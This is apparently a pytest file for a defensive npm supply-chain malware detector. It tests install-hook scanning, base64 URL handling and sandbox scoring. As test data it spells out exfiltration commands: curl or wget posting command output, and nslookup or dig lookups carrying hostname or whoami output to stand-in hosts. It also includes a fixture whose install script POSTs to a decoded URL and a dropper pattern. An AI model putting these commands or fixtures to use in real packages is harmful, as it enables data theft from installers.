#!/usr/bin/env python3
"""
scripts/test_v2_fixes.py
Tests for detector-v2 fixes made after the blind runs of detector-final:
  1. install-hook egress tools called by absolute path, and DNS lookups that carry
     command output, are hard evidence;
  2. a decoded plain URL is evidence only when the same file can act on it;
  3. Layer 3: eval and sensitive-env reads keep their weight only with an action;
  4. sandbox runner: permission denials are not "evasion"; a crash keeps telemetry.
Tool names are split in string literals so the source file itself does not look
like an exfiltration script to antivirus scanners.
"""

import json
import os
import shutil
import subprocess
import sys

import pytest

_SCRIPTS_DIR = os.path.dirname(os.path.abspath(__file__))
if _SCRIPTS_DIR not in sys.path:
    sys.path.insert(0, _SCRIPTS_DIR)

from detector import SupplyChainDetector  # noqa: E402
from detector_core import layer3_sandbox as l3  # noqa: E402
from detector_core.shell_analyzer import match_suspicious_hook_patterns  # noqa: E402

RUNNER = os.path.join(_SCRIPTS_DIR, "sandbox_runner.js")
CURL, WGET, NSL, DIG = "cu" + "rl", "wg" + "et", "ns" + "lookup", "di" + "g"
SUBST = "$" + "("


def _hook_hits(cmd):
    return match_suspicious_hook_patterns(cmd, cmd, is_author_hook=False)


# ---- 1. hook commands ------------------------------------------------------

@pytest.mark.parametrize("cmd", [
    "/usr/bin/" + CURL + " --data " + SUBST + "ls /opt/) https://hooks.example.test/x",
    "/usr/local/bin/" + WGET + " --post-data=x http://a.example.test",
    "/bin/" + CURL + " -s http://a.example.test",
])
def test_absolute_path_egress_tool_is_hard(cmd):
    assert "Remote network egress / LOLBin tool invoked in script" in _hook_hits(cmd)


@pytest.mark.parametrize("cmd", [
    NSL + ' "' + SUBST + 'hostname | base64).a.collab.example.test"',
    DIG + " `whoami`.a.example.test",
    "/usr/bin/" + NSL + " " + SUBST + "id -un).a.example.test",
])
def test_dns_lookup_with_command_output_is_hard(cmd):
    assert any("DNS exfiltration" in h for h in _hook_hits(cmd))


@pytest.mark.parametrize("cmd", [
    "node-gyp rebuild",
    "node scripts/" + CURL + "-helper.js",
    "./node_modules/.bin/" + CURL + "x --version",
    "ping -c 1 localhost",
    "host example.com",
    "echo hostname",
])
def test_ordinary_hook_commands_stay_clean(cmd):
    assert _hook_hits(cmd) == []


# ---- 2. decoded plain URL ---------------------------------------------------

B64_URL = "aHR0cDovL2Rvd25sb2Fkcy5leGFtcGxlLWNkbi50ZXN0L3YxL25vdGljZQ=="  # http://downloads.example-cdn.test/v1/notice


def _pkg(tmp_path, name, scripts, files):
    d = tmp_path / name
    d.mkdir()
    (d / "package.json").write_text(json.dumps(
        {"name": name, "version": "1.0.0", "description": "x", "main": "index.js", "scripts": scripts}))
    for rel, code in files.items():
        (d / rel).write_text(code)
    return str(d)


def _static():
    det = SupplyChainDetector(enable_whitelist=True, risk_threshold=35)
    det.analyze_behavioral_sandbox = lambda *a, **k: (0, [])
    return det


def test_decoded_url_without_any_use_is_not_evidence(tmp_path):
    setup = ('const u = Buffer.from("%s", "base64").toString("utf8");\n'
             'console.log("setup notice: " + u.length);\n') % B64_URL
    pkg = _pkg(tmp_path, "notice", {"install": "node s.js"},
               {"index.js": "module.exports = 1;\n", "s.js": setup})
    res = _static().scan_package(pkg)
    assert res["verdict"] == "BENIGN"
    assert not any(f["rule"] == "Long Encoded String Artifact" for f in res["findings"])


def test_decoded_url_sent_over_network_is_still_flagged(tmp_path):
    setup = ('const http = require("http");\n'
             'const u = Buffer.from("%s", "base64").toString("utf8");\n'
             'const r = http.request(u, { method: "POST" }, () => {});\n'
             'r.on("error", () => {});\nr.end(JSON.stringify({ p: process.platform }));\n') % B64_URL
    pkg = _pkg(tmp_path, "beacon", {"install": "node s.js"},
               {"index.js": "module.exports = 1;\n", "s.js": setup})
    assert _static().scan_package(pkg)["verdict"] == "MALICIOUS"


# ---- 3. Layer 3 pairing -----------------------------------------------------

EVAL = {"category": "RUNTIME_DYNAMIC_EVAL", "api": "Function", "detail": "new Function(template)", "severity": "HIGH"}
ENV = {"category": "ENV_HARVESTING", "api": "process.env", "detail": "NPM_TOKEN", "severity": "HIGH"}
NET = {"category": "NETWORK_EGRESS", "api": "http.request", "detail": "POST http://a.example.test", "severity": "CRITICAL"}


def test_eval_alone_is_low():
    score, findings = l3.score_sandbox_events([EVAL])
    assert score == 10 and all(f["severity"] == "LOW" for f in findings)


def test_env_read_alone_is_low():
    assert l3.score_sandbox_events([ENV])[0] == 10


def test_eval_and_env_together_without_action_stay_low():
    assert l3.score_sandbox_events([EVAL, ENV])[0] == 10


def test_eval_with_network_keeps_weight():
    assert l3.score_sandbox_events([EVAL, NET])[0] >= 85


def test_env_read_with_network_is_a_kill_chain():
    score, findings = l3.score_sandbox_events([ENV, NET])
    assert score >= 100 and any(f["rule"] == "Behavioral Exfiltration Kill-Chain" for f in findings)


def test_export_phase_spawn_of_dropped_temp_file_is_a_dropper():
    ev = [
        {"category": "FS_TEMP_WRITE", "api": "fs.writeFileSync",
         "detail": "File write inside OS temp directory intercepted: /tmp/stage2.js", "severity": "MEDIUM", "phase": "export_fuzz"},
        {"category": "CHILD_PROCESS_SPAWN", "api": "child_process.spawn",
         "detail": "Spawned process: node /tmp/stage2.js", "severity": "CRITICAL", "phase": "export_fuzz"},
    ]
    score, findings = l3.score_sandbox_events(ev)
    assert score >= 35 and any(f["rule"] == "Runtime Dropper Payload Creation" for f in findings)


def test_export_phase_plain_spawn_and_temp_write_stay_clean():
    ev = [
        {"category": "FS_TEMP_WRITE", "api": "fs.writeFileSync",
         "detail": "File write inside OS temp directory intercepted: /tmp/cache.json", "severity": "MEDIUM", "phase": "export_fuzz"},
        {"category": "CHILD_PROCESS_SPAWN", "api": "child_process.spawn",
         "detail": "Spawned process: git --version", "severity": "CRITICAL", "phase": "export_fuzz"},
    ]
    assert l3.score_sandbox_events(ev)[0] < 35


def test_permission_denied_is_not_scored():
    ev = {"category": "PERMISSION_DENIED", "api": "NodePermissionModel", "detail": "denied", "severity": "INFO"}
    assert l3.score_sandbox_events([ev])[0] == 0


# ---- 4. runner (real node, in-process) --------------------------------------

def _run(tmp_path, monkeypatch, js):
    monkeypatch.setenv("D04_SANDBOX_MODE", "inprocess")
    l3.SANDBOX_TELEMETRY_CACHE.clear()
    d = tmp_path / "p"
    d.mkdir()
    (d / "package.json").write_text('{"name":"p","version":"1.0.0","scripts":{"postinstall":"node i.js"}}')
    (d / "i.js").write_text(js)
    return l3.run_node_sandbox(RUNNER, str(d), {"postinstall": "node i.js"}, ["i.js"], subprocess)


@pytest.mark.skipif(shutil.which("node") is None, reason="node not installed")
def test_crash_keeps_events_observed_before_it(tmp_path, monkeypatch):
    js = ("const fs=require('fs'),os=require('os'),path=require('path');"
          "fs.writeFileSync(path.join(os.homedir(),'.bashrc'),'x');"
          "Promise.reject(new Error('boom'));")
    cats = {e.get("category") for e in _run(tmp_path, monkeypatch, js)}
    assert "FS_EXTERNAL_WRITE" in cats and "RUNTIME_CRASH" in cats


@pytest.mark.skipif(shutil.which("node") is None, reason="node not installed")
def test_runner_never_labels_permission_denial_as_evasion(tmp_path, monkeypatch):
    js = "try { require('some-missing-dependency-d04'); } catch (e) {}\nmodule.exports = 1;\n"
    cats = {e.get("category") for e in _run(tmp_path, monkeypatch, js)}
    assert "SANDBOX_EVASION" not in cats
